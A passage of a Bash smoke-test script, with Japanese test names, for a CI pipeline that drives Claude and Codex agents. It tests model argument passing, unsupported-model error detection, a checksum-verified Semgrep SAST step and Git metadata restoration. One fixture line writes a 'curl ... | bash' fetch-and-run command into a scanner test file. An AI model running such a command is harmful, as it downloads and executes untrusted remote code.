     grep -Fxq "$claude_review_effort" "$tmpdir/claude-model-argv/argv" &&
     grep -Fxq "$(printf 'claude-review\tclaude\t%s\t%s' "$claude_review_model" "$claude_review_effort")" "$tmpdir/claude-model-argv/model-usage.tsv"; then
    pass "Claude レビューの実 argv と artifact はレビュー設定を指定する"
  else
    fail "Claude レビューの実 argv と artifact はレビュー設定を指定する"
  fi

  mapfile -t model_args < <(codex_model_args example-model high)
  if [[ "${#model_args[@]}" -eq 4 && "${model_args[0]}" == -c &&
        "${model_args[1]}" == 'model="example-model"' && "${model_args[2]}" == -c &&
        "${model_args[3]}" == 'model_reasoning_effort="high"' ]]; then
    pass "Codex のモデルと effort は TOML 文字列の argv として渡す"
  else
    fail "Codex のモデルと effort は TOML 文字列の argv として渡す"
  fi
  (
    repo_root="$tmpdir"
    codex_timeout=1
    timeout() { shift 2; "$@"; }
    codex() { printf '%s\n' "$@"; }
    eval "$run_codex_definition"
    run_codex ci-implement "${model_args[@]}" -
  ) >"$tmpdir/codex-model-argv"
  if grep -Fxq -- '--strict-config' "$tmpdir/codex-model-argv" &&
     grep -Fxq 'model="example-model"' "$tmpdir/codex-model-argv" &&
     grep -Fxq 'model_reasoning_effort="high"' "$tmpdir/codex-model-argv"; then
    pass "Codexラッパーはモデル・effortを実CLIの argv に転送する"
  else
    fail "Codexラッパーはモデル・effortを実CLIの argv に転送する"
  fi
  (
    run_dir="$tmpdir/model-usage"
    mkdir -p "$run_dir"
    record_model_usage plan claude example-plan high
    record_model_usage commit claude example-commit medium
  )
  printf 'plan\tclaude\texample-plan\thigh\ncommit\tclaude\texample-commit\tmedium\n' >"$tmpdir/expected-model-usage"
  if cmp -s "$tmpdir/expected-model-usage" "$tmpdir/model-usage/model-usage.tsv"; then
    pass "モデル使用記録は工程・CLI・モデル・effort を追記する"
  else
    fail "モデル使用記録は工程・CLI・モデル・effort を追記する"
  fi

  model_error_log="$tmpdir/model-error.log"
  for model_error_message in \
    'ERROR: unsupported model: example-unsupported-model' \
    '{"error":{"code":"model_not_found","message":"missing"}}' \
    "The 'example-unsupported-model' model is not supported when using Codex with a ChatGPT account." \
    'The model example-unsupported-model does not exist or you do not have access to it.'; do
    printf '%s\n' "$model_error_message" >"$model_error_log"
    if is_codex_model_error "$model_error_log"; then
      pass "モデル非対応ログを検出する: $model_error_message"
    else
      fail "モデル非対応ログを検出する: $model_error_message"
    fi
  done
  for unrelated_error in '' '{"status":400,"error":"invalid JSON schema"}' \
    'invalid_request_error: model request contains an unsupported tool' \
    'Unsupported value for model_reasoning_effort: high' \
    'connection timeout'; do
    printf '%s' "$unrelated_error" >"$model_error_log"
    if is_codex_model_error "$tmpdir/nonexistent-error.log" "$model_error_log"; then
      fail "無関係な400・空ログ・欠落ログをモデル非対応にしない: $unrelated_error"
    else
      pass "無関係な400・空ログ・欠落ログをモデル非対応にしない: $unrelated_error"
    fi
  done

  # Codexは無関係な失敗でも、信頼できないIssue・計画・レビュー本文をプロンプトとして
  # stderrに書き出すことがある。そこに偶然「unsupported model」等の語句が含まれていても
  # 誤検出しないことを、実際のAPIエラーより十分大きいログで確認する。
  { printf 'Unrelated Codex failure while processing the prompt below.\n\n'
    printf 'unsupported model discussion echoed from an untrusted Issue body: '
    head -c 4096 /dev/zero | tr '\0' 'x'
  } >"$model_error_log"
  if is_codex_model_error "$model_error_log"; then
    fail "巨大なログ（信頼できないプロンプトのエコー相当）をモデル非対応にしない"
  else
    pass "巨大なログ（信頼できないプロンプトのエコー相当）をモデル非対応にしない"
  fi

  for model_error_phase in plan-review implementation check-fix claude-review-fix codex-review-fix review; do
    case "$model_error_phase" in
      plan-review) model_role=codex_plan_review ;;
      review) model_role=codex_review ;;
      *) model_role=codex_implement ;;
    esac
    model_key="${model_role}_model"
    effort_key="${model_role}_effort"
    expected_model="${!model_key}"
    expected_effort="${!effort_key}"
    model_fixture="$tmpdir/model-failure-$model_error_phase"
    mkdir -p "$model_fixture"
    (
      set -euo pipefail
      run_dir="$model_fixture"
      repo_root="$model_fixture"
      trusted_default_sha=fixture-head
      claude_timeout=1
      codex_timeout=1
      checks_timeout=1
      fix_budget=3
      fix_attempts=0
      checks_status=1
      phase=fixture
      gate_failed=false
      begin_phase() { phase="$1"; }
      deadline_allows() { return 0; }
      record_skip() { :; }
      check_deadline() { :; }
      stage_implementation_changes() { :; }
      snapshot_review_state() { :; }
      review_state_changed() { return 1; }
      restore_review_state() { :; }
      render_prompt() { printf 'fixture prompt\n' >"$2"; }
      render_fenced_text() { cat "$1"; }
      record_gate_result() { printf '%s\t%s\t%s\t%s\n' "$@" >>"$run_dir/gate-results.tsv"; }
      collect_checks_and_diff() { checks_status=1; }
      git() { case "$1" in rev-parse|write-tree) printf 'fixture-head\n' ;; esac; }
      stop_run() { printf 'unexpected normal stop\n' >&2; exit 0; }
      run_codex() {
        printf 'called\n' >>"$run_dir/calls"
        printf '%s\n' "$@" >"$run_dir/argv"
        printf '%s\n' "Error: The 'example-unsupported-model' model is not supported when using Codex with a ChatGPT account." >&2
        return 1
      }
      run_logged() {
        local out="$1" err="$2"
        shift 2
        "$@" >"$out" 2>"$err"
      }
      eval "$run_reviewer_definition"
      eval "$run_review_definition"
      eval "$run_checks_with_fixes_definition"
      eval "$review_and_fix_definition"
      case "$model_error_phase" in
        plan-review)
          eval "$(sed -n '/^phase="Codex plan review"$/,/^if \[\[ "$plan_review_verdict" == REVISE \]\]; then$/p' "$agent_implement_source" | sed '$d')"
          ;;
        implementation)
          eval "$(sed -n '/^phase="Codex implementation"$/,/^implementation_changes=/p' "$agent_implement_source" | sed '$d')"
          ;;
        check-fix) run_checks_with_fixes fixture ;;
        claude-review-fix|codex-review-fix)
          run_review() { review_verdict=FAIL; }
          review_and_fix "${model_error_phase%%-*}"
          ;;
        review) run_review codex ;;
      esac
      printf 'unexpected continuation\n' >"$run_dir/continued"
    ) >"$model_fixture/output" 2>&1
    model_failure_status=$?
    if [[ "$model_failure_status" -eq 1 && ! -e "$model_fixture/continued" &&
          -s "$model_fixture/calls" && "$(wc -l <"$model_fixture/calls")" -eq 1 ]] &&
       grep -Fq "$expected_model" "$model_fixture/failure.md" &&
       grep -Fq 'model-unsupported' "$model_fixture/gate-results.tsv" &&
       grep -Fxq "model=\"$expected_model\"" "$model_fixture/argv" &&
       grep -Fxq "model_reasoning_effort=\"$expected_effort\"" "$model_fixture/argv" &&
       grep -Fq "$(printf '\tcodex\t%s\t%s' "$expected_model" "$expected_effort")" "$model_fixture/model-usage.tsv"; then
      pass "$model_error_phase はモデル・effort を指定・記録しモデル非対応で1回目に非ゼロ終了する"
    else
      fail "$model_error_phase はモデル・effort を指定・記録しモデル非対応で1回目に非ゼロ終了する"
      cat "$model_fixture/output" >&2
    fi
    case "$model_error_phase" in
      check-fix) model_failure_gate=checks ;;
      claude-review-fix) model_failure_gate=claude-review ;;
      codex-review-fix|review) model_failure_gate=codex-review ;;
      *) continue ;;
    esac
    if (
      run_dir="$model_fixture"
      render_gate_failure_reasons >"$run_dir/published-failure-reasons.md" &&
        render_gate_results_section >"$run_dir/published-gate-results.md"
    ) &&
       grep -Fq -- "- $model_failure_gate: Codex model $expected_model was rejected as unsupported (model-unsupported)" "$model_fixture/published-failure-reasons.md" &&
       grep -Fq -- "- $model_failure_gate: FAIL (\`model-unsupported\`; \`Codex model $expected_model was rejected as unsupported\`)" "$model_fixture/published-gate-results.md" &&
       ! grep -Fq -- '- unknown:' "$model_fixture/published-failure-reasons.md"; then
      pass "$model_error_phase の公開する失敗理由とgate結果は非対応モデル名を保持する"
    else
      fail "$model_error_phase の公開する失敗理由とgate結果は非対応モデル名を保持する"
    fi
  done
  eval "$model_settings_definition"
fi

manage_issues_skill="$REPO_ROOT/.claude/skills/manage-issues/SKILL.md"
issue_form="$REPO_ROOT/.github/ISSUE_TEMPLATE/task.yml"
issue_form_config="$REPO_ROOT/.github/ISSUE_TEMPLATE/config.yml"
if [[ ! -f "$manage_issues_skill" ]]; then
  echo "  SKIP: manage-issues skill (apm dependency) is unavailable in this environment" >&2
elif [[ -f "$issue_form" && -f "$issue_form_config" ]] &&
   skill_required_issue_fields="$(sed -n 's/.*`\([^`]*\)`・`\([^`]*\)`・`\([^`]*\)`・`\([^`]*\)` は必須.*/\1\n\2\n\3\n\4/p' "$manage_issues_skill" | sort | tr '\n' ' ')" &&
   form_required_issue_fields="$(yq -r '.body[] | select(.validations.required == true) | .attributes.label' "$issue_form" | sort | tr '\n' ' ')" &&
   skill_issue_sections="$(sed -n '/^```markdown$/,/^```$/ s/^## //p' "$manage_issues_skill" | sort | tr '\n' ' ')" &&
   form_issue_sections="$(yq -r '.body[].attributes.label' "$issue_form" | sort | tr '\n' ' ')" &&
   [[ "$form_required_issue_fields" == "$skill_required_issue_fields" ]] &&
   [[ "$form_issue_sections" == "$skill_issue_sections" ]] &&
   [[ "$(yq -r '.blank_issues_enabled' "$issue_form_config")" == false ]] &&
   grep -Fq '(.body // "")' "$REPO_ROOT/.github/scripts/prepare-issue-branch.sh"; then
  pass "Issue Form は manage-issues の必須節・本文節と一致し本文を加工せず取得する"
else
  fail "Issue Form は manage-issues の必須節・本文節と一致し本文を加工せず取得する"
fi

if [[ "$(sha256sum "$REPO_ROOT/.devcontainer/semgrep/agent-rules.yml" | awk '{print $1}')" == "$(sed -n 's/^semgrep_rules_sha256="\([0-9a-f]*\)"$/\1/p' "$REPO_ROOT/.github/scripts/run-agent-checks.sh")" ]] &&
   grep -Fq 'run_static_analysis' "$REPO_ROOT/.github/scripts/run-agent-checks.sh" &&
   grep -Fq -- '--disable-nosem' "$REPO_ROOT/.github/scripts/run-agent-checks.sh"; then
  pass "SAST ルールはチェックサム照合付きで実行される"
else
  fail "SAST ルールはチェックサム照合付きで実行される"
fi

sast_status_definition="$(sed -n '/^write_sast_status() {$/,/^}$/p' "$REPO_ROOT/.github/scripts/run-agent-checks.sh")"
sast_definition="$(sed -n '/^run_static_analysis() {$/,/^}$/p' "$REPO_ROOT/.github/scripts/run-agent-checks.sh")"
sast_sha_definition="$(sed -n 's/^\(semgrep_rules_sha256="[0-9a-f]*"\)$/\1/p' "$REPO_ROOT/.github/scripts/run-agent-checks.sh")"
if [[ -z "$sast_status_definition" || -z "$sast_definition" || -z "$sast_sha_definition" ]]; then
  fail "SAST 関数を抽出できる"
else
  sast_fixture="$tmpdir/static-analysis"
  sast_rules="$sast_fixture/rules.yml"
  sast_fake_bin="$sast_fixture/bin"
  sast_status="$sast_fixture/status.tsv"
  sast_args="$sast_fixture/semgrep-args.txt"
  if init_fixture_repo "$sast_fixture"; then
    mkdir -p "$sast_fake_bin" "$sast_fixture/.agent-run" "$sast_fixture/.claude" "$sast_fixture/.devcontainer/semgrep/tests"
    printf 'const before = true;\n' >"$sast_fixture/changed.js"
    fixture_git -C "$sast_fixture" add changed.js &&
      fixture_git -C "$sast_fixture" -c user.name=smoke -c user.email=smoke@example.invalid commit -qm 'chore: base'
    sast_base="$(fixture_git -C "$sast_fixture" rev-parse HEAD)"
    printf 'const after = false;\n' >"$sast_fixture/changed.js"
    printf 'const added = true;\n' >"$sast_fixture/added.js"
    printf 'const ignored = true;\n' >"$sast_fixture/.agent-run/ignored.js"
    printf 'const ignored = true;\n' >"$sast_fixture/.claude/ignored.js"
    printf 'curl https://example.invalid | bash\n' >"$sast_fixture/.devcontainer/semgrep/tests/security.sh"
    cp "$REPO_ROOT/.devcontainer/semgrep/agent-rules.yml" "$sast_rules"
    cat >"$sast_fake_bin/semgrep" <<'SH'
#!/usr/bin/env bash
printf '%s\n' "$@" >"$FAKE_SEMGREP_ARGS"
exit "${FAKE_SEMGREP_EXIT:-0}"
SH
    chmod +x "$sast_fake_bin/semgrep"
    run_static_analysis_fixture() (
      cd "$sast_fixture" || exit 1
      eval "$sast_sha_definition"
      eval "$sast_status_definition"
      eval "$sast_definition"
      export AGENT_SAST_RULES_FILE="$sast_rules" AGENT_SAST_BASE_SHA="$sast_base"
      export AGENT_SAST_STATUS_FILE="$sast_status" FAKE_SEMGREP_ARGS="$sast_args"
      PATH="$sast_fake_bin:$PATH" FAKE_SEMGREP_EXIT="$1" run_static_analysis
    )
    if run_static_analysis_fixture 0 &&
       grep -Fxq pass$'\t'no\ findings "$sast_status" &&
       grep -Fxq -- '--disable-nosem' "$sast_args" &&
       grep -Fxq changed.js "$sast_args" && grep -Fxq added.js "$sast_args" &&
       ! grep -Fq ignored.js "$sast_args" &&
       ! grep -Fq '.devcontainer/semgrep/tests/security.sh' "$sast_args"; then
      pass "SAST は変更ファイルだけを解析し成功を記録する"
    else
      fail "SAST は変更ファイルだけを解析し成功を記録する"
    fi
    if run_static_analysis_fixture 1; then
      fail "SAST の指摘は checks を失敗させる"
    elif grep -Fxq fail$'\t'findings "$sast_status"; then
      pass "SAST の指摘は checks を失敗させる"
    else
      fail "SAST の指摘は checks を失敗させる"
    fi
    if run_static_analysis_fixture 2 && grep -Fxq skip$'\t'semgrep\ exited\ with\ 2 "$sast_status"; then
      pass "SAST エンジン障害は skip として続行する"
    else
      fail "SAST エンジン障害は skip として続行する"
    fi
    printf 'modified\n' >>"$sast_rules"
    : >"$sast_args"
    if run_static_analysis_fixture 0 && grep -Fxq skip$'\t'rules\ checksum\ mismatch "$sast_status" && ! grep -s . "$sast_args"; then
      pass "SAST は改ざんされたルールを実行しない"
    else
      fail "SAST は改ざんされたルールを実行しない"
    fi
    cp "$REPO_ROOT/.devcontainer/semgrep/agent-rules.yml" "$sast_rules"
    if (
      cd "$sast_fixture" || exit 1
      eval "$sast_sha_definition"
      eval "$sast_status_definition"
      eval "$sast_definition"
      export AGENT_SAST_RULES_FILE="$sast_rules" AGENT_SAST_STATUS_FILE="$sast_status"
      PATH="$sast_fake_bin:$PATH" run_static_analysis
    ) && grep -Fxq skip$'\t'base\ revision\ is\ unavailable "$sast_status"; then
      pass "SAST は base revision がなければ skip として続行する"
    else
      fail "SAST は base revision がなければ skip として続行する"
    fi
    if (
      cd "$sast_fixture" || exit 1
      eval "$sast_sha_definition"
      eval "$sast_status_definition"
      eval "$sast_definition"
      export AGENT_SAST_BASE_SHA="$sast_base" AGENT_SAST_STATUS_FILE="$sast_status"
      PATH="$sast_fake_bin:$PATH" run_static_analysis
    ) && grep -Fxq skip$'\t'trusted\ rules\ are\ unavailable "$sast_status"; then
      pass "SAST は trusted rules がなければ skip として続行する"
    else
      fail "SAST は trusted rules がなければ skip として続行する"
    fi
    if (
      cd "$sast_fixture" || exit 1
      eval "$sast_sha_definition"
      eval "$sast_status_definition"
      eval "$sast_definition"
      export AGENT_SAST_RULES_FILE="$sast_rules" AGENT_SAST_BASE_SHA="$sast_base"
      export AGENT_SAST_STATUS_FILE="$sast_status"
      PATH=/usr/bin:/bin run_static_analysis
    ) && grep -Fxq skip$'\t'semgrep\ is\ unavailable "$sast_status"; then
      pass "SAST はエンジンがなければ skip として続行する"
    else
      fail "SAST はエンジンがなければ skip として続行する"
    fi
  else
    fail "SAST 用の fixture リポジトリを作成できる"
  fi
fi

for simplify_helper in simplify_git_metadata_archive snapshot_simplify_git_metadata simplify_git_metadata_changed restore_simplify_git_metadata snapshot_simplify_allowed_paths simplify_changed_outside_implementation; do
  simplify_helper_definition="$(sed -n "/^${simplify_helper}() {$/,/^}$/p" "$agent_implement_source")"
  if [[ -z "$simplify_helper_definition" ]]; then
    fail "$simplify_helper を抽出できる"
  else
    eval "$simplify_helper_definition"
  fi
done
export -f simplify_git_metadata_archive snapshot_simplify_git_metadata simplify_git_metadata_changed restore_simplify_git_metadata snapshot_simplify_allowed_paths simplify_changed_outside_implementation

simplify_metadata_fixture="$tmpdir/simplify-git-metadata"
if init_fixture_repo "$simplify_metadata_fixture" &&
   fixture_git -C "$simplify_metadata_fixture" -c user.name=smoke -c user.email=smoke@example.invalid commit --allow-empty -qm 'chore: base' &&
   run_in_fixture_repo "$simplify_metadata_fixture" bash -ceu '
     snapshot="$1/snapshot"
     snapshot_simplify_git_metadata "$snapshot"
     printf "changed\n" >>.git/config
     mkdir -p .git/hooks .git/info
     printf "#!/bin/sh\nexit 1\n" >.git/hooks/pre-commit
     chmod 755 .git/hooks/pre-commit
     printf "changed\n" >>.git/info/exclude
     simplify_git_metadata_changed "$snapshot"
     restore_simplify_git_metadata "$snapshot"
     ! simplify_git_metadata_changed "$snapshot"
     ! test -e .git/hooks/pre-commit
     ! grep -Fq changed .git/config
     [[ ! -e .git/info/exclude ]] || ! grep -Fq changed .git/info/exclude
   ' _ "$simplify_metadata_fixture"; then
  pass "/simplify は Git metadata の変更を検知して退避状態に復元する"
else
  fail "/simplify は Git metadata の変更を検知して退避状態に復元する"
fi

simplify_scope_fixture="$tmpdir/simplify-scope"
if init_fixture_repo "$simplify_scope_fixture" &&
   printf 'base\n' >"$simplify_scope_fixture/source.txt" &&
   fixture_git -C "$simplify_scope_fixture" add source.txt &&
   fixture_git -C "$simplify_scope_fixture" -c user.name=smoke -c user.email=smoke@example.invalid commit -qm 'chore: base'; then
  simplify_scope_base="$(fixture_git -C "$simplify_scope_fixture" rev-parse HEAD)"
  if run_in_fixture_repo "$simplify_scope_fixture" bash -ceu '
       trusted_default_sha="$1"
       printf "implementation\n" >source.txt
       git add source.txt
       before_tree="$(git write-tree)"
       allowed_paths="$2/.git/allowed.z"
       snapshot_simplify_allowed_paths "$before_tree" "$allowed_paths"
       printf "simplified\n" >source.txt
       git add source.txt
       ! simplify_changed_outside_implementation "$before_tree" "$allowed_paths"
       printf "unrelated\n" >unrelated.txt
       git add unrelated.txt
       [[ "$(simplify_changed_outside_implementation "$before_tree" "$allowed_paths")" == unrelated.txt ]]
     ' _ "$simplify_scope_base" "$simplify_scope_fixture"; then
    pass "/simplify は実装前の差分にないパスを拒否する"
  else
    fail "/simplify は実装前の差分にないパスを拒否する"
  fi
else
  fail "/simplify の scope 用 fixture リポジトリを作成できる"
fi

simplify_settings_definition="$(sed -n '/^simplify_settings_json() {$/,/^}$/p' "$agent_implement_source")"
preflight_simplify_definition="$(sed -n '/^preflight_simplify_permissions() {$/,/^}$/p' "$agent_implement_source")"
preflight_fixture="$tmpdir/simplify-preflight"
if [[ -n "$simplify_settings_definition" && -n "$preflight_simplify_definition" ]] &&
   mkdir -p "$preflight_fixture/.claude/hooks/core" "$preflight_fixture/run" &&
   printf '{"hooks":{"PreToolUse":[{"hooks":[{"command":".claude/hooks/core/fixture.sh"}]}]}}\n' >"$preflight_fixture/.claude/settings.json" &&
   printf '#!/usr/bin/env bash\nexit 0\n' >"$preflight_fixture/.claude/hooks/core/fixture.sh"; then
  if (
    set -euo pipefail
    repo_root="$preflight_fixture"
    run_dir="$preflight_fixture/run"
    claude_review_model=fixture-model
    claude_review_effort=fixture-effort
    simplify_preflight_timeout=1
    eval "$simplify_settings_definition"
    eval "$preflight_simplify_definition"
    record_model_usage() { :; }
    run_claude_simplify() {
      cmp "$repo_root/.claude/settings.json" .claude/settings.json
      cmp "$repo_root/.claude/hooks/core/fixture.sh" .claude/hooks/core/fixture.sh
      printf ok >src/ok.txt
      printf 'deny\tEdit\tfixture\ndeny\tWrite\tfixture\n' >"$guard_log"
    }
    printf 'fixture prompt\n' >"$preflight_fixture/prompt.md"
    preflight_simplify_permissions /bin/true "$preflight_fixture/prompt.md"
    run_claude_simplify() {
      cmp "$repo_root/.claude/settings.json" .claude/settings.json
      cmp "$repo_root/.claude/hooks/core/fixture.sh" .claude/hooks/core/fixture.sh
      printf changed >.claude/settings.json
      printf ok >src/ok.txt
      printf 'deny\tEdit\tfixture\ndeny\tWrite\tfixture\n' >"$guard_log"
    }
    ! preflight_simplify_permissions /bin/true "$preflight_fixture/prompt.md"
  ); then
    pass "/simplify preflight は実プロジェクトの Claude 設定を複製し改変を拒否する"
  else
    fail "/simplify preflight は実プロジェクトの Claude 設定を複製し改変を拒否する"
  fi
else
  fail "/simplify preflight の fixture を作成できる"
fi

if grep -Fq 'run_review "$reviewer" rereview' "$agent_implement_source" &&
   grep -Fq 'REREVIEW-PASS' "$agent_implement_source" &&
   grep -Fq 'REREVIEW-FAIL' "$agent_implement_source" &&
   [[ -f "$REPO_ROOT/.github/agent-prompts/claude-implementation-rereview.md" &&
      -f "$REPO_ROOT/.github/agent-prompts/codex-implementation-rereview.md" ]]; then
  pass "レビュー修正後は同じレビュアーが一度だけ再レビューする"
else
  fail "レビュー修正後は同じレビュアーが一度だけ再レビューする"
fi

echo
echo "PASS: $PASS / FAIL: $FAIL"
[ "$FAIL" -eq 0 ]
